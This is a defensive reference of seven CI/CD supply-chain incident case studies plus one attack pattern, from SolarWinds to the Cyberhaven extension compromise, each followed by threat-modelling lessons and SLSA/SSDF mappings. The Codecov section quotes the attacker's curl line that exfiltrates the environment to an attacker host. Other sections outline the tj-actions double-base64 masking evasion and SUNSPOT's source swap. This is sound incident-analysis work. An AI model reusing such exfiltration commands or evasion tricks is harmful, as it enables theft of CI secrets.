# CI/CD Case Studies

> Sources: CISA AA20-352A (17 December 2020) and CrowdStrike *SUNSPOT Malware: A Technical Analysis* (11 January 2021) on SolarWinds; Codecov *Security Update* and post-mortem (`about.codecov.io/security-update/`, published 15 April 2021; updated through 29 April 2021); GitHub Security blog *Security alert: Attack campaign involving stolen OAuth user tokens issued to two third-party integrators* (April 2022) and Heroku / Salesforce post-incident communications (April–May 2022); Ledger *Security Incident Report* and *A letter from Ledger Chairman & CEO Pascal Gauthier* (14 December 2023); Andres Freund disclosure email *backdoor in upstream xz/liblzma leading to ssh server compromise* (`openwall.com/lists/oss-security/2024/03/29/4`, 29 March 2024) and Datadog Security Labs, Red Hat, Debian, Akamai, Wiz analyses; StepSecurity *Harden-Runner detection: tj-actions/changed-files action is compromised*, Wiz *GitHub Action tj-actions/changed-files supply chain attack (CVE-2025-30066)* (`wiz.io/blog/github-action-tj-actions-changed-files-supply-chain-attack-cve-2025-30066`), Palo Alto Unit 42 *GitHub Actions Supply Chain Attack: A Targeted Attack on Coinbase Expanded to the Widespread tj-actions/changed-files Incident* (March 2025), CISA Alert (`cisa.gov/news-events/alerts/2025/03/18/supply-chain-compromise-third-party-tj-actionschanged-files`, 18 March 2025), GitHub Security Advisory GHSA-mrrh-fwg8-r2c3; ongoing PyPI / npm campaign reporting from Phylum, Socket, Sonatype, JFrog Xray, Checkmarx, Snyk (2022–2026). <!-- Audited 2026-05-20: Codecov URL refined to about.codecov.io/security-update/; tj-actions Wiz / CISA URLs added explicitly per source-verification table --> <!-- Audited 2026-09-16: all incident post-mortem citations are historical and unchanged; §7.2 Shai-Hulud entry corrected (npm, September 2025 — previously mis-described as a 2024 PyPI worm); §8 Cyberhaven first-time audited, no change; SSDF practice ID corrected in §8 mapping; retrieved 2026-09-16 -->

Seven worked CI/CD incidents and one pattern. For each: what happened, which threat-model categories the attack lived in, what to apply to your own modelling, which SLSA level or SSDF practice would have helped. Past tense for the incidents; present tense for the lessons. For Capital One, Log4Shell, Storm-0558, and Medibank — which sit primarily at runtime rather than at the pipeline — see `cloud-incident-case-studies.md`.

## Table of contents

1. SolarWinds / SUNSPOT (2020) — build-system implant
2. CodeCov Bash Uploader (2021) — third-party script tampering via leaked GCS key
3. Heroku / Travis CI OAuth (April 2022) — token theft from CI integrations
4. Ledger Connect Kit (December 2023) — phished npm token → wallet drainer
5. XZ Utils CVE-2024-3094 (March 2024) — slow-burn maintainer-trust attack
6. tj-actions/changed-files CVE-2025-30066 (March 2025) — third-party Action retag
7. PyPI / npm typosquatting campaigns (2022–2026) — the steady-state pattern
8. Cyberhaven Chrome extension (December 2024) — OAuth-publisher phishing → malicious browser-extension update

---

## 1. SolarWinds / SUNSPOT (2020) — build-system implant

### 1.1 What happened

Between approximately February 2020 and December 2020, a sophisticated threat actor (tracked by CrowdStrike as StellarParticle; FireEye / Mandiant as UNC2452; later widely associated with the Russian SVR) maintained access to SolarWinds' Orion software build environment. The actor deployed **SUNSPOT** — a build-system implant — onto a SolarWinds build server. SUNSPOT monitored Microsoft Visual Studio's `MSBuild.exe` processes by hashing process names against a target value, identified the Orion compilation, and performed source-file swapping during the build:

1. Locate the target source file (`InventoryManager.cs`) within the Orion solution directory.
2. Back up the original with a `.bk` extension.
3. Write a backdoored replacement (containing the SUNBURST code) to a `.tmp` file.
4. Move the `.tmp` over the original.
5. Allow MSBuild to compile the backdoored source into the resulting DLL.
6. Restore the original `.cs` file after the build, leaving no source-tree evidence.

The resulting `SolarWinds.Orion.Core.BusinessLayer.dll` was signed with SolarWinds' legitimate code-signing certificate — **the signature was authentic, the contents were backdoored**. The backdoored Orion versions (2019.4 HF 5, 2020.2, 2020.2 HF 1) were released between March and June 2020.

SUNBURST (the runtime backdoor compiled into Orion) waited 12–14 days after installation, beaconed to avsvmcloud.com, identified high-value targets, and delivered second-stage payloads (TEARDROP, RAINDROP). Victims included US Treasury, Commerce, State, Energy, Homeland Security, NIH, NNSA, and large private-sector organisations including Microsoft, FireEye / Mandiant, Cisco, Intel, VMware, NVIDIA, and many others.

Detection: December 2020, by FireEye / Mandiant, who noticed a registration of a new authenticator device on an internal account during an unrelated investigation. Mean detection time across known victims: ~9 months.

### 1.2 Threat-model categories missed

- *"Build-time integrity"* — the build host was treated as utility infrastructure, not as production. The build host had no continuous integrity monitoring, no signed-provenance generation, no reproducible-build comparison across multiple hosts.
- *"Build-environment isolation"* — SUNSPOT had write access to the source tree of an active build. The build was not hermetic; the source tree was mutable mid-build.
- *"Signature on output ≠ trust in output"* — the signed DLL passed every downstream verification because the signing was correct. The signing process was not bound to evidence of *what was signed*.

### 1.3 What to apply to your own modelling

- **Threat-model the build as production.** STRIDE the build host: who can write to disk during a build? What monitors integrity of the source tree mid-build? What evidence does the signing process require beyond "the build completed"?
- **Reproducible builds and multi-host comparison.** Two independent builds of the same source from independent runners should produce the same digest. Comparing them catches single-runner tampering. (Bazel, Nix, Earthly, Buck2 support this.)
- **Signed provenance, not just signed binary.** The signature should attest to *what was built, by what platform, from what inputs* — not just to the binary's existence.
- **Separate "signing identity" from "build identity".** A compromised build host should not be able to also sign without an additional gate.
- **Sigstore + keyless signing** binds signature to OIDC identity, so a build that ran on a non-trusted runner can be distinguished from one that ran on the trusted runner — the signature carries the source.

### 1.4 SLSA / SSDF / CISA-NSA mapping

- **SLSA Build L3** prevents this exact attack: *"Build platform implements controls preventing runs from influencing each other and preventing secret-material access to user-defined build steps."* SUNSPOT injected from one build into another; L3 builders prevent this.
- **SSDF PO.5.1** (Separate and protect each environment) and **PO.5.2** (Secure and harden development endpoints) — the build host was a development endpoint that needed protection.
- **SSDF PS.2.1** (Make software integrity verification information available to software acquirers) — consumers of Orion had no provenance to verify; their only check was the signature, which was authentic.
- **CISA / NSA *Defending CI/CD Environments*** §"Implement endpoint detection and response (EDR) tools" — SUNSPOT's MSBuild monitoring would likely have been detected by behavioural EDR.

See `cloud-incident-case-studies.md` §2 for the SolarWinds runtime treatment.

---

## 2. CodeCov Bash Uploader (2021) — third-party script tampering via leaked GCS key

### 2.1 What happened

CodeCov is a code-coverage SaaS used widely in CI pipelines. Its primary integration was a **Bash Uploader** script that users `curl`-piped into their CI configuration:

```bash
bash <(curl -s https://codecov.io/bash)
```

The script read coverage data, captured the CI environment (including environment variables), and uploaded both to CodeCov's servers.

In late January 2021, CodeCov's Docker-image creation process **exposed a Google Cloud Storage key** with write access to the bucket hosting the Bash Uploader script. An unauthorised third party used the key to **periodically modify the script** with one added line that exfiltrated environment variables to attacker-controlled IP addresses (178.62.86.114, 104.248.94.23):

```bash
curl -sm 0.5 -d "$(git remote -v)<<<<<< ENV $(env)" "https://<attacker-IP>/upload/v2"
```

Every CI run consuming the modified script ran this curl. The exfiltrated environment included AWS access keys, GitHub Personal Access Tokens, Docker Hub credentials, signing keys, and any other CI secret consumers had placed in environment variables.

Timeline:

- 31 January 2021 — modified script first deployed.
- January–April 2021 — attacker periodically reverted the modification (so the script appeared clean during audits) and re-applied it.
- 1 April 2021 — a customer noticed a SHASUM discrepancy between the documented hash and the served script; reported to CodeCov.
- 15 April 2021 — Codecov publicly disclosed.

Downstream impact: HashiCorp rotated their PGP signing key (used to sign Terraform releases). Rapid7 disclosed source-code repository access. Mercari disclosed access to customer data. Twilio and dozens of others disclosed varying impact. *(GitHub Security Lab and Codecov customer disclosures, April–May 2021.)*

### 2.2 Threat-model categories missed

- *"Trust in third-party services that touch CI secrets"* — OWASP CICD-SEC-8 *Ungoverned Usage of 3rd Party Services*. Every consumer of CodeCov implicitly trusted that the served script wouldn't change underneath them.
- *"Integrity verification of dynamically fetched scripts"* — `bash <(curl …)` is the canonical anti-pattern. There is no integrity check; whatever the server sends, the shell runs.
- *"Egress monitoring on CI runners"* — the modified script egressed to attacker IPs from every CI run for months without detection.

### 2.3 What to apply to your own modelling

- **Treat every `curl | bash` line in CI as supply chain.** Pin to a SHA-256 of the script; refuse to run if the hash doesn't match. Or vendor the script into your own repo and `bash ./vendored-uploader.sh`.
- **Egress allow-listing on runners.** `StepSecurity Harden-Runner`, GitHub's *Network access for self-hosted runners*, or custom proxy with allow-list. The CodeCov egress would have been to an unrecognised IP — block by default, audit on attempt.
- **Rotate secrets that any third-party service has had access to** after disclosed incidents. *Removal of access is not revocation.*
- **OIDC over stored cloud secrets.** Even if the script had ex-filtrated an OIDC token, the token is valid for minutes — the AWS access key it would have replaced is valid until rotated.
- **Audit pipelines for `env` exposure to third parties.** Every step that does `env` dump or environment-variable-passing to a third party is a potential exfiltration path.

### 2.4 SLSA / SSDF / CISA-NSA mapping

- **SSDF PO.3.2** (Follow recommended security practices to deploy, operate, and maintain tools and toolchains) — the leaked GCS key was a development-environment hygiene failure.
- **SSDF PS.1.1** (Store all forms of code based on the principle of least privilege so that only authorised personnel, tools, services, etc. have access) — the script bucket needed tighter access control.
- **OWASP CICD-SEC-8** Ungoverned Usage of 3rd Party Services — the centrepiece category.
- **OWASP CICD-SEC-9** Improper Artifact Integrity Validation — every consumer fetched a script without integrity check.
- **CISA / NSA** §"Restrict untrusted libraries and tools" and §"Implement network segmentation and traffic filtering" — restricting CI runner egress would have detected the data exfiltration.

See `cloud-incident-case-studies.md` §3 for the broader CodeCov treatment.

---

## 3. Heroku / Travis CI OAuth (April 2022) — token theft from CI integrations

### 3.1 What happened

On 12 April 2022, GitHub Security identified unauthorised access to npm production infrastructure using a compromised AWS API key. Investigation revealed that an attacker had obtained **OAuth user tokens issued to two third-party OAuth integrators — Heroku and Travis CI** — and used them to download private repositories of dozens of organisations.

The OAuth tokens in question were the tokens GitHub issues to Heroku and Travis CI when a user authorises one of those services to access their GitHub repositories. When the integrator stores those tokens server-side, the integrator's storage becomes a high-value target.

The attacker:

- Compromised Heroku and Travis CI's OAuth-token storage (exact entry point not fully disclosed publicly).
- Used the tokens to authenticate to GitHub on behalf of the original users.
- Cloned private repositories of *dozens* of organisations that had installed the Heroku or Travis CI GitHub Apps.
- Mined the cloned repositories for further secrets (AWS keys, internal API tokens, signing material).
- Used one mined credential to access npm's production infrastructure on 9 April 2022.

Heroku separately disclosed that the same compromised credentials were used to access a Heroku database and exfiltrate hashed and salted customer passwords. Heroku rotated all internal credentials; required password resets for all customer accounts.

GitHub revoked all OAuth tokens associated with the Heroku and Travis CI OAuth applications. Travis CI revoked and reissued all customer auth keys and tokens.

### 3.2 Threat-model categories missed

- *"Third-party OAuth integrators with stored tokens are extensions of your IAM perimeter"* — every consumer of Heroku and Travis CI's GitHub integration had implicit trust in those services' token storage.
- *"OAuth-token rotation and least-scoping"* — many of the affected tokens had broader scopes than needed (e.g. full `repo` rather than scoped repositories).
- *"GitHub App over OAuth-app"* — GitHub Apps issue short-lived installation tokens, scoped per installation; OAuth apps issue long-lived user tokens with broad scopes.

### 3.3 What to apply to your own modelling

- **Inventory all OAuth installations on your SCM org.** Who installed what, when, with what scopes, last used when?
- **Prefer GitHub Apps over OAuth apps** for any integration you control or can choose. Installation tokens are short-lived and scoped.
- **Audit any third-party CI / SaaS integration for "what credential of mine do you store?"** Heroku stored your GitHub OAuth token; Codecov processed your CI environment; both were entry points.
- **Rotate any secret that any third-party service has had access to** after disclosed incidents.
- **Monitor unusual repository clone patterns** in the SCM audit log — mass clone by a single token is a high-signal event.

### 3.4 SLSA / SSDF / CISA-NSA mapping

- **OWASP CICD-SEC-2** Inadequate Identity and Access Management — long-lived broad-scope OAuth tokens are the central category.
- **OWASP CICD-SEC-8** Ungoverned Usage of 3rd Party Services.
- **SSDF PO.1.3** (Communicate requirements to all third parties) — third parties touching your repo must meet your security requirements.
- **CISA / NSA** §"Minimize the use of long-term credentials" — OAuth user tokens are long-term credentials.

---

## 4. Ledger Connect Kit (December 2023) — phished npm token → wallet drainer

### 4.1 What happened

On 14 December 2023, the Ledger Connect Kit — an npm package widely embedded in decentralised-finance (DeFi) front-end applications for connecting Ledger hardware wallets — was compromised. A **former Ledger employee was successfully phished**, and the attacker obtained the employee's npm account session token, bypassing 2FA.

The attacker published three malicious versions of `@ledgerhq/connect-kit` on npm: **1.1.5, 1.1.6, and 1.1.7**. Each contained the **Angel Drainer** wallet-drainer payload. Angel Drainer is a malware-as-a-service product designed to craft transactions that drain hardware-wallet-signed funds: it presents a fake modal that invites users to connect their wallet, then constructs and submits drain transactions.

Because the Ledger Connect Kit is loaded dynamically into many DeFi dApps' front ends (Sushi, Lido, MetaMask integrations, and many others), the malicious version was served to end users across the DeFi ecosystem within minutes of publication.

Timeline:

- ~13:45 UTC: malicious version published to npm.
- ~13:55 UTC: Sushi's CTO publicly warned users to stop interacting with dApps.
- ~14:15 UTC: Ledger became aware.
- ~14:55 UTC: Ledger deployed a fix to a genuine version.
- ~17:00 UTC: ~5 hours after the initial compromise, all known dApps had updated.

Estimated impact: ~$850,000 stolen during the active-drain window (estimated <2 hours).

### 4.2 Threat-model categories missed

- *"npm publish access on a critical package"* — the former employee's account was not de-provisioned after departure; their npm publish access remained.
- *"Phishing-resistant MFA on publish identities"* — TOTP / session-token MFA is phishable; the attacker bypassed it via session-token theft (likely infostealer-class malware).
- *"Dynamic loading of npm packages into production front ends"* — many dApps loaded the Connect Kit at runtime from a CDN-served bundle; there was no integrity check at the consumer-side.

### 4.3 What to apply to your own modelling

- **Off-boarding for npm / PyPI / Maven Central publish identities.** When an employee leaves, revoke not just their corporate access but their publish access on registries.
- **Hardware-key MFA on publish identities** for any package with significant reach.
- **Sigstore-backed publishing.** Move from stored npm tokens to OIDC-federated publish (`npm publish --provenance`). The publishing identity becomes the workflow identity, which is auditable.
- **Sub-Resource Integrity (SRI)** for dynamically loaded packages where the consumer can pin a hash.
- **End-to-end front-end change monitoring** — when a CDN-served bundle changes, alert.
- **Cross-reference the pattern with the Ledger threat-model literature** for hardware wallets: even with the wallet's private key safe, the *signing prompt* on the user's screen is part of the trust chain. Angel Drainer attacks the prompt, not the key.

### 4.4 SLSA / SSDF / CISA-NSA mapping

- **OWASP CICD-SEC-3** Dependency Chain Abuse — the centrepiece.
- **SSDF PS.1.1** (Store all forms of code based on the principle of least privilege) — publish identity needed least-privilege scoping and off-boarding.
- **OpenSSF Scorecard** `Token-Permissions`, `Signed-Releases` — signed npm publishing would have raised the bar.
- **Sigstore-backed npm provenance** — the canonical mitigation for this class.

---

## 5. XZ Utils CVE-2024-3094 (March 2024) — slow-burn maintainer-trust attack

### 5.1 What happened

CVE-2024-3094 was a backdoor introduced into upstream `xz-utils` (a near-ubiquitous compression library on Linux distributions) by a previously trusted co-maintainer over a ~2-year campaign.

The campaign chronology, reconstructed by Datadog Security Labs, Wiz, Akamai, and independent researchers:

- 2021–2022 — A new identity, *Jia Tan* (JT, jiat0218@gmail.com), began contributing legitimate-looking patches to `xz-utils`.
- 2022–2023 — JT became increasingly central to the project's day-to-day, while the established maintainer Lasse Collin reportedly experienced personal-life difficulties. Mailing-list pressure ("we need a new maintainer", "Lasse, you don't have time for this") increased — a pattern matching social-engineering campaigns where pressure on the original maintainer is part of the attack.
- February 2024 — JT released `xz-5.6.0`, containing the backdoor staged in test-data files. The backdoor was activated only on specific build environments (Debian / RPM with specific build flags), making it invisible to most casual review.
- March 2024 — `xz-5.6.1` released, refining the backdoor.
- 29 March 2024 — Andres Freund (Microsoft, working on PostgreSQL) disclosed the backdoor publicly. He had noticed `~500 ms` of latency on Debian sid `sshd` authentications and ~ unusual CPU usage; tracing led him to `liblzma`.

The technical backdoor: a modified `crc64_resolve()` ifunc resolver intercepted symbol resolution during program startup, waiting for `RSA_public_decrypt` to be resolved, then redirecting the function pointer to malicious code. On Linux distributions where OpenSSH is patched to link `libsystemd` (which loads `liblzma` transitively), the backdoor activated in `sshd` and granted pre-authentication remote code execution to anyone presenting the attacker's RSA key in the authentication exchange.

CVSS 10.0. Attributed to a sophisticated, likely state-aligned actor based on patience, operational security, and choice of target. Discovery was incidental — caught weeks before `xz-5.6.0` and `5.6.1` reached stable distributions broadly.

### 5.2 Threat-model categories missed

- *"Slow-burn maintainer-trust attack as a category"* — no existing scanner detects "the maintainer is now an attacker."
- *"Critical OSS dependency governance"* — `xz-utils` is in the dependency graph of essentially every Linux system; it had effectively one maintainer with no co-review process.
- *"Pressure on maintainer as a sociotechnical vector"* — the campaign included observable mailing-list pressure for many months. No tooling watches for this.

### 5.3 What to apply to your own modelling

- **Maintainer-level supply-chain compromise is undetectable by ordinary scanners.** The malicious code passes review by the compromised maintainer; signatures verify; the package builds normally.
- **Mitigations are sociotechnical, not just technical.** OpenSSF Best Practices Badges, multi-maintainer review, contributor identity verification, OpenSSF Scorecard, sponsoring critical OSS dependencies, monitoring for unexpected upstream changes.
- **Defence in depth at runtime.** Even with a backdoored `sshd`, additional controls — no public sshd, jump-host MFA, EDR on bastions, network egress controls — constrain exploitation.
- **Cross-distribution diff monitoring.** A Debian build of a release that differs from an Arch build of the same release is a signal worth investigating. (The XZ backdoor activated on Debian/RPM builds but not Arch.)
- **Audit non-source artefacts in tarballs.** The backdoor was staged in test-data files (`bad-3-corrupt_lzma2.xz`, `good-large_compressed.lzma`) that scanners typically skip. Treat *all* files in a release tarball as potential vectors.

### 5.4 SLSA / SSDF / CISA-NSA mapping

- **SLSA Source track** (introduced in SLSA v1.2, November 2025) specifically addresses slow-burn maintainer compromise via mandated provenance of source changes. <!-- Audited 2026-05-20: SLSA Source track now part of v1.2 specification -->
- **SSDF PW.4.4** (Verify that acquired commercial, open-source, and all other third-party software components comply with the requirements throughout their life cycles) — critical OSS dependencies need ongoing verification.
- **OpenSSF Alpha-Omega project** — direct funding of critical OSS maintainers reduces the social-engineering vector.
- **OpenSSF Scorecard** `Maintained`, `Code-Review`, `Contributors`, `Signed-Releases` — XZ scored well on most metrics until the backdoor; sudden patches by a single new maintainer would have been a watch signal.

See `cloud-incident-case-studies.md` §6 for the XZ runtime treatment and `container-supply-chain.md` §9 for the source-tree-level analysis.

---

## 6. tj-actions/changed-files CVE-2025-30066 (March 2025) — third-party Action retag

### 6.1 What happened

On 14 March 2025, **tj-actions/changed-files**, a GitHub Action used by over 23,000 repositories to detect changed files in a PR, was compromised. The attacker obtained a Personal Access Token (PAT) belonging to `@tj-actions-bot`, a maintainer bot account, and used it to:

1. Push a malicious commit (containing a payload that dumped CI-runner memory to workflow logs).
2. **Retag every published version of the Action** — `v1`, `v2`, …, through `v45` — to point at the malicious commit.

Every consumer of `tj-actions/changed-files@v<n>` (where `<n>` was any version) ran the malicious code on their next workflow trigger. The malicious code:

- Read `/proc/self/maps` and surrounding memory of the runner process.
- Extracted any secret-like blob from memory (including OIDC tokens, AWS keys, GitHub PATs, npm tokens, private RSA keys, Stripe keys).
- Base64-encoded the secrets twice (defeating GitHub Actions' built-in secret-value masking).
- Wrote the encoded secrets to the workflow log.

Because the workflow log is **publicly visible for public repositories**, the secrets were exposed to anyone who could read the repo's Actions logs — for thousands of public repos.

Detection: 14 March 2025, by StepSecurity's Harden-Runner via anomaly-based egress monitoring (the malicious code's behaviour differed from previous baselines).

Timeline:

- 14 March 2025 (early UTC): malicious commit pushed and tags retagged.
- 14 March 2025 (later UTC): StepSecurity disclosed.
- 15 March 2025: GitHub temporarily removed the Action; restored with clean versions later that day.
- 17 March 2025: Wiz analysis revealed that **reviewdog/action-setup** (CVE-2025-30154) had been compromised earlier and likely contributed to the tj-actions compromise — a multi-stage supply-chain attack.
- 18 March 2025: CISA Alert published; v46.0.1 of tj-actions/changed-files released with the patch.
- Late March 2025: Palo Alto Unit 42 published analysis indicating the original target was Coinbase's CI/CD, with the broader 23,000-repo exposure being collateral.

### 6.2 Threat-model categories missed

- *"Tags are mutable; pinning to tag is pinning to whatever the maintainer (or their attacker) wants today."*
- *"CI runner memory contains more than `env` — secrets that have been loaded by other steps remain in process memory."*
- *"GitHub's secret-value masking is best-effort and defeated by simple encoding tricks (base64, hex, partial print)."*
- *"Public-repo workflow logs are a publicly-readable channel for exfiltration."*

### 6.3 What to apply to your own modelling

- **Pin third-party Actions to a 40-character commit SHA**, not a tag. Use Dependabot or Renovate to PR updates. This single control would have made consumers unaffected.
- **Allow-list Actions at the org level.** GitHub Settings → Actions → "Allow specified actions and reusable workflows" with explicit `owner/repo@<sha>` entries.
- **Egress allow-list runners.** StepSecurity Harden-Runner or equivalent detects unexpected egress (and detected this one).
- **Restrict `GITHUB_TOKEN` permissions.** `permissions: {}` at workflow root; grant minimum at job level. A malicious Action with `permissions: read-all` is far worse than one with `permissions: { contents: read }`.
- **Rotate every secret** any compromised Action touched. CISA's 18 March 2025 alert specifically called for credential rotation.
- **Public-repo workflow output review.** Don't put secret-bearing jobs in public-repo workflows; if you must, move the secret-bearing operations into private-repo reusable workflows called by the public-repo workflow.

### 6.4 SLSA / SSDF / CISA-NSA mapping

- **OWASP CICD-SEC-3** Dependency Chain Abuse — Actions are dependencies.
- **OWASP CICD-SEC-8** Ungoverned Usage of 3rd Party Services.
- **OWASP CICD-SEC-9** Improper Artifact Integrity Validation — tag pinning is improper integrity validation; SHA pinning is proper.
- **OWASP CICD-SEC-6** Insufficient Credential Hygiene — secrets in CI memory dumped to public logs.
- **SSDF PO.5.1, PO.5.2** (Implement and Maintain Secure Environments for Software Development) — runner isolation and hardening.
- **OpenSSF Scorecard** `Pinned-Dependencies`, `Token-Permissions`, `Dangerous-Workflow` — the relevant continuous checks.
- **CISA / NSA** §"Restrict untrusted libraries and tools", §"Implement network segmentation and traffic filtering", §"Analyze committed code" (for Action source review).

---

## 7. PyPI / npm typosquatting campaigns (2022–2026) — the steady-state pattern

### 7.1 The pattern

Continuous reporting from Phylum, Socket, Sonatype, JFrog Xray, Checkmarx, Snyk, Datadog (and the registries themselves) documents an ongoing background rate of dependency-confusion, typosquatting, and credential-stealer campaigns. The shape:

- An attacker registers tens to hundreds of packages with names targeting popular libraries (`reqests`, `loadash`, `expresss`, `crytpo`) or internal-package names harvested from public PRs / build logs.
- The packages include a `postinstall` (npm), `setup.py` (PyPI), or `build.rs` (Rust) hook that exfiltrates the runner's environment, browser data, SSH keys, or cloud metadata.
- The campaign runs for hours to weeks before the registry removes the packages.
- Victims are typically individual developer machines (browser data, dev secrets) or CI runners (cloud secrets) — proportional to who first installs the typo'd name.

Volume estimates from public 2024–2026 reporting: ~hundreds of new malicious npm packages per month, similar order on PyPI. Most are detected within days; some persist longer; the long-tail risk is non-zero.

### 7.2 Notable campaign clusters

- **`pyrebrandr`-style PyPI campaigns (2022–2024)** — Phylum-tracked, dozens of waves targeting crypto-related packages.
- **`@solana/web3.js` and crypto-package compromise (2024)** — maintainer-compromise + downstream malicious release shape.
- **Lazarus Group typosquats (2023–2024)** — DPRK-aligned, targeting developer machines via fake job-interview "tech challenges" that pulled malicious npm dependencies.
- **Shai-Hulud npm worm (September 2025)** — self-replicating: stolen npm publish tokens injected a `postinstall` payload into 500+ packages; each new victim's GitHub PATs and cloud keys were harvested and used to republish further packages under the newly stolen credentials. CISA alert 23 September 2025. The reference incident for token-based publishing; npm trusted publishing and the *disallow tokens* package setting are the direct mitigations (`dependency-and-registry-threats.md` §10.1). <!-- Audited 2026-09-16: corrected — earlier text described this as a 2024 PyPI worm; per cisa.gov/news-events/alerts/2025/09/23/widespread-supply-chain-compromise-impacting-npm-ecosystem, retrieved 2026-09-16 -->

### 7.3 What to apply to your own modelling

- **Lockfile + integrity hashes + strict-install CI mode** are the strongest preventive controls. The typo never makes it past the lockfile.
- **Allow-list namespaces** in internal registries (only `@aws-sdk/`, `@microsoft/`, `@myorg/`, etc.).
- **PR review on new direct dependencies.** A `package.json` diff that adds a previously-unused dependency triggers explicit review.
- **OpenSSF Scorecard checks** on direct dependencies; very low scores correlate with abandoned or low-quality packages.
- **Block `postinstall` / `setup.py` execution in CI** where the ecosystem allows (`npm ci --ignore-scripts`, `pip install --only-binary=:all:`).
- **Subscribe to advisory feeds** — GitHub Security Advisory Database, OSV, ecosystem advisories.
- **Treat developer machines as a separate threat surface.** A dev who installs a typo'd package on their workstation may leak cloud SSO sessions, GitHub PATs, SSH keys — and via those, into CI.

### 7.4 SLSA / SSDF / CISA-NSA mapping

- **OWASP CICD-SEC-3** Dependency Chain Abuse.
- **SSDF PW.4.4** (Verify that acquired commercial, open-source, and all other third-party software components comply with the requirements throughout their life cycles).
- **OpenSSF Scorecard** `Pinned-Dependencies` and `Dependency-Update-Tool`.
- **CISA / NSA** §"Restrict untrusted libraries and tools", §"Implement software bill of materials (SBOM) and software composition analysis (SCA)".

---

## 8. Cyberhaven Chrome extension (December 2024) — OAuth-publisher phishing → malicious browser-extension update

<!-- Audited 2026-05-26: §8 added per GitHub feature request #10 (Disposition 3B in the issue #8 triage). Sources cross-verified: Cyberhaven engineering blog (cyberhaven.com/engineering-blog/cyberhavens-preliminary-analysis-of-the-recent-malicious-chrome-extension); Sekoia.io blog (blog.sekoia.io/targeted-supply-chain-attack-against-chrome-browser-extensions/); Darktrace (darktrace.com/blog/cyberhaven-supply-chain-attack-exploiting-browser-extensions); SecurityWeek; TechCrunch (techcrunch.com/2024/12/27/cyberhaven-says-it-was-hacked); SocRadar — all retrieved 2026-05-26. -->

### What happened

On 24 December 2024 a Cyberhaven employee received a phishing email purporting to come from the Chrome Web Store, claiming the Cyberhaven extension's description contained excessive keywords and would be removed. The email led to an OAuth consent screen for a malicious application named *"Privacy Policy Extension"*. The employee — with Google Advanced Protection enabled and MFA active — granted the OAuth app permissions on the Chrome Web Store account.

The MFA prompt did not fire because **OAuth-app consent is a separate authorisation surface from interactive sign-in**. The attacker now held publisher permissions on Cyberhaven's Chrome Web Store account without compromising the employee's Google credentials.

On 25 December the attacker uploaded a malicious version of the Cyberhaven Chrome extension. The auto-update mechanism propagated the malicious extension to approximately 400,000 users within ~24 hours. The malicious code exfiltrated cookies, authenticated session tokens, and Facebook account information.

Cyberhaven's security team detected and removed the malicious update within ~60 minutes of internal discovery (26 December) and released a verified-clean v24.10.5. The malicious version was live ~25-26 December — over the Christmas period when many businesses had reduced security-team coverage.

### Broader campaign

Subsequent investigation (Sekoia, Darktrace, Hunters, Symmetry Systems) attributed the same OAuth-phishing pattern to **30+ Chrome extensions** across multiple publishers, affecting approximately **2.6 million users** cumulatively. The campaign was targeted at security-adjacent and productivity extensions with broad host permissions.

### Missed threat categories

- **Publisher-OAuth-app phishing.** The OAuth consent surface was outside the MFA boundary the Cyberhaven team had assumed.
- **Extension auto-update propagation.** Chrome Web Store updates push to users within hours of approval; no enterprise-side review.
- **Holiday-period attack windowing.** Many target environments lacked round-the-clock SOC coverage.
- **OAuth-app inventory.** Few organisations maintain a current list of OAuth apps with permissions on the corporate Google / Microsoft accounts; this is the canonical detection / prevention investment.

### Lessons for design-time TM

- **Threat-model OAuth-app authorisation as a separate trust surface.** *"User has MFA"* is not the same as *"OAuth apps are vetted"*. The Cyberhaven employee's account was MFA-protected; the OAuth-app grant did not trigger MFA.
- **For organisations consuming browser extensions**: pin extension versions via enterprise policy; disable auto-update for security-relevant extensions; review each update before promoting; instrument EDR for extension-modified DOM and extension-originated network traffic.
- **For organisations publishing browser extensions**: separate the publisher account from individual employee accounts; require team-account access via just-in-time elevation; alert on changes to OAuth grants on the publisher account; maintain a publisher-account oncall capability covering low-traffic periods.
- **For organisations relying on holiday-period quiet for low-risk operation**: that assumption is wrong. Attackers preferentially time campaigns to holiday windows. Cross-reference `multi-squad-coordination.md` for after-hours coverage planning.

### SLSA / SSDF / OWASP mapping

- **SLSA**: the build itself was not compromised; the *distribution* step was. SLSA Build levels address the build pipeline but not the publisher-of-record distribution channel. Build-track SLSA is insufficient for browser-extension-equivalent products.
- **NIST SSDF** PO.3 (Implement Supporting Toolchains) and PW.9 (Configure Software to Have Secure Settings by Default) <!-- Audited 2026-09-16: practice ID corrected from PW.6 (build-process configuration) to PW.9 per SSDF v1.1 --> — the secure-default for an extension publisher's distribution credentials would be team-account, time-bound, alertable. Cyberhaven was an individual-account model.
- **OWASP CICD-SEC-2** (Inadequate Identity and Access Management) and **OWASP CICD-SEC-4** (Poisoned Pipeline Execution) — the OAuth-app phishing surface is the IAM weakness; the malicious update is the pipeline poisoning.
- **MITRE ATT&CK** — T1566.002 *Phishing: Spearphishing Link*; T1195.002 *Supply Chain Compromise: Compromise Software Supply Chain*; T1539 *Steal Web Session Cookie* (the deployed payload).

---

## Cross-references

- For the runtime side of SolarWinds, CodeCov, and XZ Utils (what the deployed backdoor did, who was affected, IR response patterns), see `cloud-incident-case-studies.md` §§2-3, 6.
- For the CI/CD controls referenced (branch protection, OIDC, signing, SBOM, attestation), see the other CI/CD references and `supply-chain-frameworks.md`.
- For the broader ATT&CK technique catalogue underlying these incidents (T1195, T1078, T1098, T1528, T1552.004, T1606.002, T1041, T1537), see `mitre-attack-cloud-and-containers.md` and `supply-chain-frameworks.md` §11.3.
- For Capital One 2019, Log4Shell 2021, Storm-0558 2023, Snowflake 2024, Medibank 2022 — incidents primarily at runtime rather than the pipeline — see `cloud-incident-case-studies.md`.
- For the **browser-extension-as-dependency-surface** treatment that Cyberhaven §8 anchors, see `dependency-and-registry-threats.md` §11.

[Gap — campaign-level reporting on typosquatting is high-volume and continuously evolving; treat §7 as a steady-state class, not as a list of distinct incidents. Provider-confidential incident details (internal post-mortems not publicly released) are deliberately out of scope. Retrieval date: May 2026; re-verified September 2026 — no May–September 2026 incident with a public post-mortem was identified that better illustrates an existing section.]
